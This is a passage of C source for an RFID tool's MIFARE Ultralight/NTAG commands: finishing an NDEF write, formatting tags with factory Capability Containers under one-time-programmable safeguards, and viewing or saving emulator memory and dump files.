    for (uint8_t idx = 1; idx < ARRAYLEN(UL_TYPES_ARRAY); idx++) {
        if ((tagtype & UL_TYPES_ARRAY[idx]) == UL_TYPES_ARRAY[idx]) {

            int avail = (UL_MEMORY_ARRAY[idx] + 1 - MFU_NDEF_FIRST_BLOCK) * MFU_BLOCK_SIZE;
            if (avail > 0 && ndef_size > avail) {
                PrintAndLogEx(INFO, "NDEF data area ( %u bytes ) is larger than the tag ( %d bytes ), using tag size"
                              , ndef_size
                              , avail
                             );
                ndef_size = avail;
            }
            break;
        }
    }

    // MLEN can announce up to 2040 bytes but WRITE addresses blocks with a single
    // byte, so block 255 is the last one we can reach.
    if (ndef_size > MFU_NDEF_MAX_BYTES) {
        ndef_size = MFU_NDEF_MAX_BYTES;
    }

    if (tlv_len > ndef_size) {
        DropField();
        PrintAndLogEx(ERR, "NDEF message is too large for this tag");
        PrintAndLogEx(ERR, "    message..... " _RED_("%zu") " bytes", tlv_len);
        PrintAndLogEx(ERR, "    tag holds... " _GREEN_("%u") " bytes", ndef_size);
        return PM3_EINVARG;
    }

    DropField();

    // ------------------------------------------------------------------
    // write it out, one block at a time
    // ------------------------------------------------------------------
    uint8_t keytype = 0;
    if (has_auth_key || has_pwd) {
        if ((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C) {
            keytype = 1; // UL_C auth
        } else if ((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES) {
            keytype = 3; // UL_AES auth
        } else {
            keytype = 2; // UL_EV1/NTAG auth
        }
    }

    // pad the tail so the last block is complete
    size_t padded_len = (tlv_len + (MFU_BLOCK_SIZE - 1)) & ~((size_t)MFU_BLOCK_SIZE - 1);
    uint16_t blocks = (uint16_t)(padded_len / MFU_BLOCK_SIZE);

    PrintAndLogEx(INFO, "Writing " _YELLOW_("%u") " blocks ( %zu bytes ) from block " _YELLOW_("%d")
                  , blocks
                  , padded_len
                  , MFU_NDEF_FIRST_BLOCK
                 );
    PrintAndLogEx(INFO, "Press " _GREEN_("<Enter>") " to abort");

    for (uint16_t i = 0; i < blocks; i++) {

        if (kbd_enter_pressed()) {
            PrintAndLogEx(NORMAL, "");
            PrintAndLogEx(WARNING, "aborted via keyboard!");
            if (i > 0) {
                PrintAndLogEx(WARNING, "tag holds a partially written NDEF message, blocks %d..%u"
                              , MFU_NDEF_FIRST_BLOCK
                              , MFU_NDEF_FIRST_BLOCK + i - 1
                             );
            }
            return PM3_EOPABORTED;
        }

        uint8_t blockno = (uint8_t)(MFU_NDEF_FIRST_BLOCK + i);

        res = mfu_write_block(tlv + (i * MFU_BLOCK_SIZE), MFU_BLOCK_SIZE, keytype, auth_key_ptr, blockno, use_schann);
        if (res != PM3_SUCCESS) {
            PrintAndLogEx(NORMAL, "");

            // a timeout means no answer from the device
            if (res == PM3_ETIMEOUT) {
                PrintAndLogEx(FAILED, "Write block %u ( " _RED_("timeout") " )", blockno);
            } else {
                PrintAndLogEx(FAILED, "Write block %u ( " _RED_("fail") " )", blockno);
            }
            PrintAndLogEx(HINT, "Hint: Check password / key!");

            if (i > 0) {
                PrintAndLogEx(WARNING, "tag holds a partially written NDEF message, blocks %d..%u"
                              , MFU_NDEF_FIRST_BLOCK
                              , blockno - 1
                             );
            }
            return PM3_ESOFT;
        }

        PrintAndLogEx(INPLACE, "Block %u / %u", i + 1, blocks);
    }

    DropField();

    PrintAndLogEx(NORMAL, "");
    PrintAndLogEx(SUCCESS, "Write ( " _GREEN_("ok") " )");
    PrintAndLogEx(HINT, "Hint: Try `" _YELLOW_("hf mfu ndefread") "` to verify");
    PrintAndLogEx(NORMAL, "");
    return PM3_SUCCESS;
}

// NDEF formatting - restores the NXP factory delivery content (Capability
// Container + empty NDEF message) for the detected tag type. Block 3 is OTP.
// Per-type sources and rationale: doc/mfu_ndef_format_notes.md
typedef struct {
    uint64_t tagtype;
    const char *name;
    uint8_t page[3][MFU_BLOCK_SIZE];  // pages 03h, 04h, 05h
} mfu_ndef_format_t;

static const mfu_ndef_format_t mfu_ndef_format_table[] = {
    { MFU_TT_UL,          "MIFARE Ultralight",         {{0xE1, 0x10, 0x06, 0x00}, {0x03, 0x00, 0xFE, 0x00}, {0x00, 0x00, 0x00, 0x00}} },
    { MFU_TT_UL_C,        "MIFARE Ultralight C",       {{0xE1, 0x10, 0x12, 0x00}, {0x03, 0x00, 0xFE, 0x00}, {0x00, 0x00, 0x00, 0x00}} },
    { MFU_TT_UL_EV1_48,   "MIFARE Ultralight EV1 48",  {{0xE1, 0x10, 0x06, 0x00}, {0x03, 0x00, 0xFE, 0x00}, {0x00, 0x00, 0x00, 0x00}} },
    { MFU_TT_UL_EV1_128,  "MIFARE Ultralight EV1 128", {{0xE1, 0x10, 0x10, 0x00}, {0x03, 0x00, 0xFE, 0x00}, {0x00, 0x00, 0x00, 0x00}} },
    { MFU_TT_NTAG_203,    "NTAG203",                   {{0xE1, 0x10, 0x12, 0x00}, {0x03, 0x00, 0xFE, 0x00}, {0x00, 0x00, 0x00, 0x00}} },
    { MFU_TT_NTAG_210,    "NTAG210",                   {{0xE1, 0x10, 0x06, 0x00}, {0x03, 0x00, 0xFE, 0x00}, {0x00, 0x00, 0x00, 0x00}} },
    { MFU_TT_NTAG_210u,   "NTAG210u",                  {{0xE1, 0x10, 0x06, 0x00}, {0x03, 0x00, 0xFE, 0x00}, {0x00, 0x00, 0x00, 0x00}} },
    { MFU_TT_NTAG_212,    "NTAG212",                   {{0xE1, 0x10, 0x10, 0x00}, {0x01, 0x03, 0x90, 0x0A}, {0x34, 0x03, 0x00, 0xFE}} },
    { MFU_TT_NTAG_213,    "NTAG213",                   {{0xE1, 0x10, 0x12, 0x00}, {0x01, 0x03, 0xA0, 0x0C}, {0x34, 0x03, 0x00, 0xFE}} },
    { MFU_TT_NTAG_213_F,  "NTAG213F",                  {{0xE1, 0x10, 0x12, 0x00}, {0x01, 0x03, 0xA0, 0x0C}, {0x34, 0x03, 0x00, 0xFE}} },
    { MFU_TT_NTAG_213_TT, "NTAG213TT",                 {{0xE1, 0x10, 0x12, 0x00}, {0x01, 0x03, 0xA0, 0x0C}, {0x34, 0x03, 0x00, 0xFE}} },
    { MFU_TT_NTAG_213_C,  "NTAG213C",                  {{0xE1, 0x10, 0x12, 0x00}, {0x01, 0x03, 0xA0, 0x0C}, {0x34, 0x03, 0x00, 0xFE}} },
    { MFU_TT_NTAG_215,    "NTAG215",                   {{0xE1, 0x10, 0x3E, 0x00}, {0x03, 0x00, 0xFE, 0x00}, {0x00, 0x00, 0x00, 0x00}} },
    { MFU_TT_NTAG_216,    "NTAG216",                   {{0xE1, 0x10, 0x6D, 0x00}, {0x03, 0x00, 0xFE, 0x00}, {0x00, 0x00, 0x00, 0x00}} },
    { MFU_TT_NTAG_216_F,  "NTAG216F",                  {{0xE1, 0x10, 0x6D, 0x00}, {0x03, 0x00, 0xFE, 0x00}, {0x00, 0x00, 0x00, 0x00}} },
};

static const mfu_ndef_format_t *mfu_get_ndef_format(uint64_t tagtype) {
    for (size_t i = 0; i < ARRAYLEN(mfu_ndef_format_table); i++) {
        uint64_t tt = mfu_ndef_format_table[i].tagtype;
        if ((tagtype & tt) == tt) {
            return &mfu_ndef_format_table[i];
        }
    }
    return NULL;
}

int CmdHF14MfuNDEFFormat(const char *Cmd) {

    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu ndefformat",
                  "Format a MIFARE Ultralight / NTAG tag for NDEF by writing the Capability\n"
                  "Container to block 3, followed by an empty NDEF message.\n"
                  "\n"
                  "Writes NXP factory delivery content for the detected tag type. Block 3 is\n"
                  "One Time Programmable; unknown types and unreachable CCs are refused.\n"
                  "\n"
                  "Note: the tag is re-selected and re-authenticated for each block written.",
                  "hf mfu ndefformat\n"
                  "hf mfu ndefformat -v\n"
                  "hf mfu ndefformat --erase\n"
                  "hf mfu ndefformat -k FFFFFFFF\n"
                  "hf mfu ndefformat -k 49454D4B41455242214E4143554F5946\n"
                  "hf mfu ndefformat -d E1101200 --force"
                 );

    void *argtable[] = {
        arg_param_begin,
        arg_str0("k", "key", "<hex>", "Authentication key ( UL-C/UL-AES 16 bytes, EV1/NTAG 4 bytes )"),
        arg_lit0("l", NULL, "Swap entered key endianness"),
        arg_str0("d", "data", "<hex>", "Capability Container to write, 4 bytes. Overrides the detected type"),
        arg_lit0(NULL, "erase", "Also zero the rest of the NDEF data area"),
        arg_lit0(NULL, "force", "Continue on an unknown tag type, or with an oversized -d value"),
        arg_lit0("v",  "verbose", "Verbose output"),
        arg_lit0(NULL, "schann", "use secure channel. Must have key"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, true);

    int ak_len = 0;
    uint8_t authenticationkey[16] = {0x00};
    CLIGetHexWithReturn(ctx, 1, authenticationkey, &ak_len);
    bool swap_endian = arg_get_lit(ctx, 2);

    int cc_len = 0;
    uint8_t cc_override[MFU_BLOCK_SIZE] = {0x00};
    CLIGetHexWithReturn(ctx, 3, cc_override, &cc_len);

    bool erase = arg_get_lit(ctx, 4);
    bool force = arg_get_lit(ctx, 5);
    bool verbose = arg_get_lit(ctx, 6);
    bool use_schann = arg_get_lit(ctx, 7);
    CLIParserFree(ctx);

    if ((cc_len != 0) && (cc_len != MFU_BLOCK_SIZE)) {
        PrintAndLogEx(WARNING, "Capability Container must be %d bytes, got %d", MFU_BLOCK_SIZE, cc_len);
        return PM3_EINVARG;
    }

    bool has_auth_key = false;
    bool has_pwd = false;
    switch (ak_len) {
        case 0:
            break;
        case 4:
            has_pwd = true;
            break;
        case 16:
            has_auth_key = true;
            break;
        default:
            PrintAndLogEx(WARNING, "ERROR: Key is incorrect length\n");
            return PM3_EINVARG;
    }

    if (use_schann && (has_auth_key == false)) {
        PrintAndLogEx(WARNING, "Secure channel must be called with key");
        return PM3_EINVARG;
    }

    uint8_t version[8] = {0};
    uint64_t tagtype = mfu_get_type(version, 3);
    if (tagtype == MFU_TT_UL_ERROR) {
        PrintAndLogEx(WARNING, "No Ultralight / NTAG based tag found");
        return PM3_ESOFT;
    }

    ul_print_type(tagtype, 0);

    const mfu_ndef_format_t *fmt = mfu_get_ndef_format(tagtype);
    if (fmt == NULL) {
        if (cc_len == 0) {
            PrintAndLogEx(FAILED, "Don't know the Capability Container for this tag type");
            PrintAndLogEx(INFO, "Block 3 is One Time Programmable, a wrong value can not be undone");
            PrintAndLogEx(HINT, "Hint: Use `" _YELLOW_("hf mfu ndefformat -d <hex> --force") "`");
            return PM3_ENOTIMPL;
        }
        if (force == false) {
            PrintAndLogEx(FAILED, "Unknown tag type, add `" _YELLOW_("--force") "` to write anyway");
            return PM3_EINVARG;
        }
        if (erase) {
            PrintAndLogEx(FAILED, "Refusing to erase on an unknown tag type");
            PrintAndLogEx(INFO, "The end of the data area can not be established, so the erase");
            PrintAndLogEx(INFO, "could run into the lock bytes, configuration or key pages.");
            return PM3_EINVARG;
        }
    }

    // pages 03h, 04h and 05h as they will be written
    uint8_t pages[3][MFU_BLOCK_SIZE] = {{0}};
    if (fmt != NULL) {
        memcpy(pages, fmt->page, sizeof(pages));
    } else {
        // unknown type, -d plus --force: user supplied CC and an empty NDEF message
        const uint8_t empty[2][MFU_BLOCK_SIZE] = {{0x03, 0x00, 0xFE, 0x00}, {0x00, 0x00, 0x00, 0x00}};
        memcpy(pages[1], empty[0], MFU_BLOCK_SIZE);
        memcpy(pages[2], empty[1], MFU_BLOCK_SIZE);
    }

    if (cc_len == MFU_BLOCK_SIZE) {

        // -d must not announce more memory than this tag type actually has
        if ((fmt != NULL) && (cc_override[2] > fmt->page[0][2]) && (force == false)) {
            PrintAndLogEx(FAILED, "Capability Container announces more memory than this tag has");
            PrintAndLogEx(INFO, "    requested... %d bytes ( MLEN %02X )", cc_override[2] * 8, cc_override[2]);
            PrintAndLogEx(INFO, "    tag holds... %d bytes ( MLEN %02X )", fmt->page[0][2] * 8, fmt->page[0][2]);
            PrintAndLogEx(INFO, "Block 3 is One Time Programmable, this can not be undone.");
            PrintAndLogEx(HINT, "Hint: Try `" _YELLOW_("--force") "` if you really mean it");
            return PM3_EINVARG;
        }

        memcpy(pages[0], cc_override, MFU_BLOCK_SIZE);
    }

    if (verbose) {
        PrintAndLogEx(INFO, "Tag type... " _YELLOW_("%s"), (fmt != NULL) ? fmt->name : "unknown");
        for (uint8_t i = 0; i < 3; i++) {
            PrintAndLogEx(INFO, "Block %2u... %s"
                          , MFU_NDEF_CC_BLOCK + i
                          , sprint_hex_inrow(pages[i], MFU_BLOCK_SIZE)
                         );
        }
    }

    uint8_t *auth_key_ptr = authenticationkey;
    if (swap_endian) {
        if (ak_len == 16) {
            if ((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C) {
                auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 8);
            } else if ((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES) {
                auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 16);
            }
        } else if (ak_len == 4) {
            auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 4);
        }
    }

    iso14a_card_select_t card;
    uint8_t pack[4] = {0, 0, 0, 0};
    if (ul_auth_select(&card, tagtype, (has_auth_key || has_pwd), auth_key_ptr, pack, sizeof(pack), use_schann) == PM3_ESOFT) {
        return PM3_ESOFT;
    }

    // read blocks 0..3 so the current Capability Container can be inspected
    uint8_t data[16] = {0x00};
    int status = ul_read(0, data, sizeof(data), use_schann);
    DropField();

    if (status <= 0) {
        PrintAndLogEx(ERR, "Error: tag didnt answer to READ");
        return PM3_ESOFT;
    }

    if (status != 16) {
        PrintAndLogEx(ERR, "Error: tag returned %d bytes, need 16 to read the NDEF Container", status);
        return PM3_ESOFT;
    }

    // block 3 is OTP: refuse a target the current content can't reach via OR
    uint8_t *cur = data + (MFU_NDEF_CC_BLOCK * MFU_BLOCK_SIZE);
    bool blank = true;
    bool reachable = true;
    for (uint8_t i = 0; i < MFU_BLOCK_SIZE; i++) {
        if (cur[i] != 0x00) {
            blank = false;
        }
        if ((cur[i] | pages[0][i]) != pages[0][i]) {
            reachable = false;
        }
    }

    if (reachable == false) {
        PrintAndLogEx(FAILED, "Capability Container can not be written on this tag");
        PrintAndLogEx(INFO, "    on tag now... " _RED_("%s"), sprint_hex_inrow(cur, MFU_BLOCK_SIZE));
        PrintAndLogEx(INFO, "    wanted....... " _GREEN_("%s"), sprint_hex_inrow(pages[0], MFU_BLOCK_SIZE));
        PrintAndLogEx(INFO, "Block 3 is One Time Programmable. A write is OR'ed with the current");
        PrintAndLogEx(INFO, "content, so a bit that is already 1 can not be cleared again.");
        ndef_print_CC(cur);
        return PM3_EINVARG;
    }

    if (blank == false) {
        PrintAndLogEx(WARNING, "Tag already carries a Capability Container ( " _YELLOW_("%s") " )"
                      , sprint_hex_inrow(cur, MFU_BLOCK_SIZE)
                     );
        if (verbose) {
            ndef_print_CC(cur);
        }
    }

    uint8_t keytype = 0;
    if (has_auth_key || has_pwd) {
        if ((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C) {
            keytype = 1; // UL_C auth
        } else if ((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES) {
            keytype = 3; // UL_AES auth
        } else {
            keytype = 2; // UL_EV1/NTAG auth
        }
    }

    // erase range from the table MLEN, never from -d - can't run past user memory
    uint16_t last_block = MFU_NDEF_CC_BLOCK + 2;
    if (erase && (fmt != NULL)) {
        last_block = (uint16_t)(MFU_NDEF_CC_BLOCK + (fmt->page[0][2] * 2));
    }

    // block 255 is the last one WRITE can reach with its single address byte
    if (last_block > 0xFF) {
        PrintAndLogEx(INFO, "Data area runs past block 255, stopping at the last addressable block");
        last_block = 0xFF;
    }

    uint16_t total = (uint16_t)(last_block - MFU_NDEF_CC_BLOCK + 1);

    PrintAndLogEx(INFO, "Writing " _YELLOW_("%u") " blocks from block " _YELLOW_("%d"), total, MFU_NDEF_CC_BLOCK);
    PrintAndLogEx(INFO, "Press " _GREEN_("<Enter>") " to abort");

    uint16_t done = 0;
    const uint8_t zeros[MFU_BLOCK_SIZE] = {0x00, 0x00, 0x00, 0x00};

    for (uint16_t blockno = MFU_NDEF_CC_BLOCK; blockno <= last_block; blockno++) {

        if (kbd_enter_pressed()) {
            PrintAndLogEx(NORMAL, "");
            PrintAndLogEx(WARNING, "aborted via keyboard!");
            if (done > 0) {
                PrintAndLogEx(WARNING, "tag holds a partially written NDEF data area, blocks %d..%u"
                              , MFU_NDEF_CC_BLOCK
                              , blockno - 1
                             );
            }
            return PM3_EOPABORTED;
        }

        const uint8_t *src = zeros;
        if (blockno < MFU_NDEF_CC_BLOCK + 3) {
            src = pages[blockno - MFU_NDEF_CC_BLOCK];
        }

        int res = mfu_write_block(src, MFU_BLOCK_SIZE, keytype, auth_key_ptr, (uint8_t)blockno, use_schann);
        if (res != PM3_SUCCESS) {
            PrintAndLogEx(NORMAL, "");

            // a timeout means no answer from the device
            if (res == PM3_ETIMEOUT) {
                PrintAndLogEx(FAILED, "Write block %u ( " _RED_("timeout") " )", blockno);
            } else {
                PrintAndLogEx(FAILED, "Write block %u ( " _RED_("fail") " )", blockno);
            }
            PrintAndLogEx(HINT, "Hint: Check password / key!");

            if (done > 0) {
                PrintAndLogEx(WARNING, "tag holds a partially written NDEF data area, blocks %d..%u"
                              , MFU_NDEF_CC_BLOCK
                              , blockno - 1
                             );
            }
            return PM3_ESOFT;
        }

        done++;
        PrintAndLogEx(INPLACE, "Block %u / %u", done, total);
    }

    DropField();
    PrintAndLogEx(NORMAL, "");

    // read the formatted blocks back rather than trust the write status alone
    if (ul_auth_select(&card, tagtype, (has_auth_key || has_pwd), auth_key_ptr, pack, sizeof(pack), use_schann) == PM3_ESOFT) {
        PrintAndLogEx(WARNING, "Wrote the tag but could not re-select it to verify");
        PrintAndLogEx(HINT, "Hint: Try `" _YELLOW_("hf mfu ndefread") "` to check it yourself");
        return PM3_ESOFT;
    }

    uint8_t verify[16] = {0x00};
    status = ul_read(MFU_NDEF_CC_BLOCK, verify, sizeof(verify), use_schann);
    DropField();

    if (status != 16) {
        PrintAndLogEx(WARNING, "Wrote the tag but could not read it back to verify");
        PrintAndLogEx(HINT, "Hint: Try `" _YELLOW_("hf mfu ndefread") "` to check it yourself");
        return PM3_ESOFT;
    }

    // the read started at block 3, so the three formatted blocks are at offset 0
    if (memcmp(verify, pages[0], MFU_BLOCK_SIZE) != 0) {
        PrintAndLogEx(FAILED, "Capability Container did not take");
        PrintAndLogEx(INFO, "    wanted...... " _GREEN_("%s"), sprint_hex_inrow(pages[0], MFU_BLOCK_SIZE));
        PrintAndLogEx(INFO, "    on tag now.. " _RED_("%s"), sprint_hex_inrow(verify, MFU_BLOCK_SIZE));
        PrintAndLogEx(HINT, "Hint: Block 3 is OTP, check whether its block locking bit is set");
        return PM3_ESOFT;
    }

    if (memcmp(verify + MFU_BLOCK_SIZE, pages[1], 2 * MFU_BLOCK_SIZE) != 0) {
        PrintAndLogEx(FAILED, "Capability Container is correct but the empty NDEF message is not");
        // one sprint_hex_inrow() call per line: it returns a shared static buffer
        PrintAndLogEx(INFO, "    wanted...... " _GREEN_("%s"), sprint_hex_inrow(pages[1], 2 * MFU_BLOCK_SIZE));
        PrintAndLogEx(INFO, "    on tag now.. " _RED_("%s"), sprint_hex_inrow(verify + MFU_BLOCK_SIZE, 2 * MFU_BLOCK_SIZE));
        PrintAndLogEx(HINT, "Hint: Check the lock bytes");
        return PM3_ESOFT;
    }

    if (verbose) {
        PrintAndLogEx(INFO, "Verified blocks %d..%d against the tag", MFU_NDEF_CC_BLOCK, MFU_NDEF_CC_BLOCK + 2);
    }

    PrintAndLogEx(SUCCESS, "Format ( " _GREEN_("ok") " )");
    PrintAndLogEx(HINT, "Hint: Try `" _YELLOW_("hf mfu ndefwrite") "` to write a NDEF message");
    PrintAndLogEx(NORMAL, "");
    return PM3_SUCCESS;
}
// utility function. Retrieves emulator memory
static int GetMfuDumpFromEMul(mfu_dump_t **buf) {

    mfu_dump_t *dump = calloc(1, sizeof(mfu_dump_t));
    if (dump == NULL) {
        PrintAndLogEx(WARNING, "Failed to allocate memory");
        return PM3_EMALLOC;
    }

    PrintAndLogEx(INFO, "downloading from emulator memory");
    if (!GetFromDevice(BIG_BUF_EML, (uint8_t *)dump, MFU_MAX_BYTES + MFU_DUMP_PREFIX_LENGTH, 0, NULL, 0, NULL, 2500, false)) {
        PrintAndLogEx(WARNING, "Fail, transfer from device time-out");
        free(dump);
        return PM3_ETIMEOUT;
    }

    *buf = dump ;
    return PM3_SUCCESS ;
}

static int CmdHF14AMfuEView(const char *Cmd) {
    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu eview",
                  "Displays emulator memory\n"
                  "By default number of pages shown depends on defined tag type.\n"
                  "You can override this with option --end.",
                  "hf mfu eview\n"
                  "hf mfu eview --end 255 -> dumps whole memory"
                 );

    void *argtable[] = {
        arg_param_begin,
        arg_int0("e", "end", "<dec>", "index of last block"),
        arg_lit0("z", "dense", "dense dump output style"),
        arg_lit0("v", "verbose", "verbose output, decode the UL-C config"),
        arg_param_end
    };

    CLIExecWithReturn(ctx, Cmd, argtable, true);
    int end = arg_get_int_def(ctx, 1, -1);
    bool dense_output = (g_session.dense_output || arg_get_lit(ctx, 2));
    bool verbose = arg_get_lit(ctx, 3);
    CLIParserFree(ctx);

    bool override_end = (end != -1) ;

    if (override_end && (end < 0 || end > MFU_MAX_BLOCKS)) {
        PrintAndLogEx(WARNING, "Invalid value for end: " _RED_("%d") ". Must be be positive integer < %d", end, MFU_MAX_BLOCKS);
        return PM3_EINVARG ;
    }

    mfu_dump_t *dump ;
    int res = GetMfuDumpFromEMul(&dump) ;
    if (res != PM3_SUCCESS) {
        return res ;
    }

    if (override_end) {
        ++end ;
    } else {
        end = dump->pages + 1;
    }

    mfu_print_dump(dump, end, 0, dense_output);

    ulc_cfg_vuln_t ulc_vuln = ULC_CFG_UNKNOWN;
    if (verbose) {
        ulc_vuln = mfu_print_dump_ulc_config(dump, end);
    }

    if (ndef_detect_message(dump->data, end * MFU_BLOCK_SIZE)) {
        PrintAndLogEx(HINT, "Hint: Try `" _YELLOW_("hf mfu ndefread")"`");
    }

    ulc_print_vuln_hint(ulc_vuln);
    free(dump);
    return PM3_SUCCESS;
}

static int CmdHF14AMfuESave(const char *Cmd) {
    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu esave",
                  "Saves emulator memory to a MIFARE Ultralight/NTAG dump file ( bin/json )\n"
                  "By default number of pages saved depends on defined tag type.\n"
                  "You can override this with option --end.",
                  "hf mfu esave\n"
                  "hf mfu esave --end 255 -> saves whole memory\n"
                  "hf mfu esave -f hf-mfu-04010203040506-dump"
                 );

    void *argtable[] = {
        arg_param_begin,
        arg_int0("e", "end", "<dec>", "index of last block"),
        arg_str0("f", "file", "<fn>", "Specify a filename for dump file"),
        arg_param_end
    };

    CLIExecWithReturn(ctx, Cmd, argtable, true);
    int end = arg_get_int_def(ctx, 1, -1);

    char filename[FILE_PATH_SIZE];
    int fnlen = 0 ;
    CLIParamStrToBuf(arg_get_str(ctx, 2), (uint8_t *)filename, FILE_PATH_SIZE, &fnlen);

    CLIParserFree(ctx);

    bool override_end = (end != -1) ;

    if (override_end && (end < 0 || end > MFU_MAX_BLOCKS)) {
        PrintAndLogEx(WARNING, "Invalid value for end:%d. Must be be positive integer <= %d.", end, MFU_MAX_BLOCKS);
        return PM3_EINVARG ;
    }

    // get dump from memory
    mfu_dump_t *dump ;
    int res = GetMfuDumpFromEMul(&dump) ;
    if (res != PM3_SUCCESS) {
        return res ;
    }

    // initialize filename
    if (fnlen < 1) {
        PrintAndLogEx(INFO, "Using UID as filename");
        uint8_t uid[7] = {0};
        memcpy(uid, (uint8_t *) & (dump->data), 3);
        memcpy(uid + 3, (uint8_t *) & (dump->data) + 4, 4);
        strcat(filename, "hf-mfu-");
        FillFileNameByUID(filename, uid, "-dump", sizeof(uid));
    }

    if (override_end) {
        end ++ ;
    } else {
        end = dump->pages ;
    }

    // save dump. Last block contains PACK + RFU
    uint16_t datalen = (end + 1) * MFU_BLOCK_SIZE + MFU_DUMP_PREFIX_LENGTH;
    res = pm3_save_dump(filename, (uint8_t *)dump, datalen, jsfMfuMemory);

    free(dump);
    return res;
}

// Derive the tag type from the dump header,  version bytes and page count.
// Uses the same version byte signatures as ul_select_card() does on a live tag.
static uint64_t mfu_dump_get_tagtype(const mfu_dump_t *card) {

    if (memcmp(card->version, "\x00\x04\x03\x01\x04\x00\x0F\x03", 8) == 0 ||
            memcmp(card->version, "\x00\x04\x03\x02\x04\x00\x0F\x03", 8) == 0 ||
            memcmp(card->version, "\x00\x04\x03\x03\x04\x00\x0F\x03", 8) == 0) {
        return MFU_TT_UL_AES;
    }

    // UL-C has no GET_VERSION,  the dump holds zeroes there
    bool version_zero = true;
    for (uint8_t i = 0; i < ARRAYLEN(card->version); i++) {
        if (card->version[i] != 0x00) {
            version_zero = false;
            break;
        }
    }

    if (version_zero && card->pages == MAX_ULC_BLOCKS) {
        return MFU_TT_UL_C;
    }

    return MFU_TT_UNKNOWN;
}

// UL-C config and key page lock from a dump, needs pages 0x28..0x2B
static ulc_cfg_vuln_t mfu_print_dump_ulc_config(const mfu_dump_t *card, uint16_t block_cnt) {
    if ((mfu_dump_get_tagtype(card) != MFU_TT_UL_C) || (block_cnt < (0x2B + 1))) {
        return ULC_CFG_UNKNOWN;
    }
    ulc_cfg_vuln_t v = ulc_print_configuration(card->data + (0x28 * MFU_BLOCK_SIZE));
    ulc_print_config_verdict(v);
    return v;
}

// `hf mfu dump` appends the authentication key to the dump when one was given.
// UL-C:   pages 0x2C..0x2F,  stored as SwapEndian64(key, 16, 8)
// UL-AES: pages 0x30..0x33,  stored as SwapEndian64(key, 16, 16)
static void mfu_print_dump_keys(mfu_dump_t *card, uint16_t block_cnt) {

    uint64_t tagtype = mfu_dump_get_tagtype(card);

    uint8_t page;
    if ((tagtype == MFU_TT_UL_C) && (block_cnt > (MFU_ULC_KEY0_PAGE + 3))) {
        page = MFU_ULC_KEY0_PAGE;
    } else if ((tagtype == MFU_TT_UL_AES) && (block_cnt > (MFU_AES_KEY0_PAGE + 3))) {
        page = MFU_AES_KEY0_PAGE;
    } else {
        return;
    }

    uint8_t *key = card->data + (page * MFU_BLOCK_SIZE);

    PrintAndLogEx(NORMAL, "");
    if (tagtype == MFU_TT_UL_C) {
        PrintAndLogEx(INFO, "--- " _CYAN_("UL-C 3DES key") " -------------------------");
    } else {
        PrintAndLogEx(INFO, "--- " _CYAN_("UL-AES key") " ----------------------------");
    }

    uint8_t zeros[MIFAREU3P_KEY_SIZE] = {0x00};
    if (memcmp(key, zeros, sizeof(zeros)) == 0) {
        PrintAndLogEx(INFO, "    " _RED_("n/a") " - page %u..%u is all zero", page, page + 3);
        PrintAndLogEx(HINT, "Hint: Try `" _YELLOW_("hf mfu dump -k <key>") "` to store the key in the dump");
        return;
    }

    if (tagtype == MFU_TT_UL_C) {
        ulc_print_3deskey(key);
    } else {
        ulaes_print_key(key);
    }
}

static int CmdHF14AMfuView(const char *Cmd) {

    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu view",
                  "Print a MIFARE Ultralight/NTAG dump file ( bin/eml/json )",
                  "hf mfu view -f hf-mfu-01020304-dump.bin\n"
                  "hf mfu view --selftest"
                 );
    void *argtable[] = {
        arg_param_begin,
        arg_str0("f", "file", "<fn>", "Specify a filename for dump file"),
        arg_lit0("v", "verbose", "Verbose output"),
        arg_lit0("z", "dense", "dense dump output style"),
        arg_lit0(NULL, "selftest", "Run the dump parsers self tests and exit"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, false);
    int fnlen = 0;
    char filename[FILE_PATH_SIZE];
    CLIParamStrToBuf(arg_get_str(ctx, 1), (uint8_t *)filename, FILE_PATH_SIZE, &fnlen);
    bool verbose = arg_get_lit(ctx, 2);
    bool dense_output = (g_session.dense_output || arg_get_lit(ctx, 3));
    bool selftest = arg_get_lit(ctx, 4);
    CLIParserFree(ctx);

    if (selftest) {
        return transit_mfu_selftest();
    }

    if (fnlen == 0) {
        PrintAndLogEx(ERR, "Specify a filename with `-f` or run `--selftest`");
        return PM3_EINVARG;
    }

    // read dump file
    uint8_t *dump = NULL;
    size_t bytes_read = 0;
    int res = pm3_load_dump(filename, (void **)&dump, &bytes_read, (MFU_MAX_BYTES + MFU_DUMP_PREFIX_LENGTH));
    if (res != PM3_SUCCESS) {
        return res;
    }

    if (bytes_read < MFU_DUMP_PREFIX_LENGTH) {
        PrintAndLogEx(ERR, "Error, dump file is too small");
        free(dump);
        return PM3_ESOFT;
    }

    res = convert_mfu_dump_format(&dump, &bytes_read, verbose);
    if (res != PM3_SUCCESS) {
        PrintAndLogEx(FAILED, "Failed convert on load to new Ultralight/NTAG format");
        free(dump);
        return res;
    }

    uint16_t block_cnt = ((bytes_read - MFU_DUMP_PREFIX_LENGTH) / MFU_BLOCK_SIZE);

    if (verbose) {
        PrintAndLogEx(INFO, "File: " _YELLOW_("%s"), filename);
        PrintAndLogEx(INFO, "File size %zu bytes, file blocks %d ( 0x%x )", bytes_read, block_cnt, block_cnt);
    }

    mfu_dump_t *p = (mfu_dump_t *)dump;
    mfu_print_dump(p, block_cnt, 0, dense_output);

    ulc_cfg_vuln_t ulc_vuln = ULC_CFG_UNKNOWN;
    if (verbose) {
        ulc_vuln = mfu_print_dump_ulc_config(p, block_cnt);
        mfu_print_dump_keys(p, block_cnt);
    }

    // we need to skip prefix
    if (ndef_detect_message(p->data, block_cnt * MFU_BLOCK_SIZE)) {
        PrintAndLogEx(HINT, "Hint: Try `" _YELLOW_("hf mfu ndefread")"`");
    }

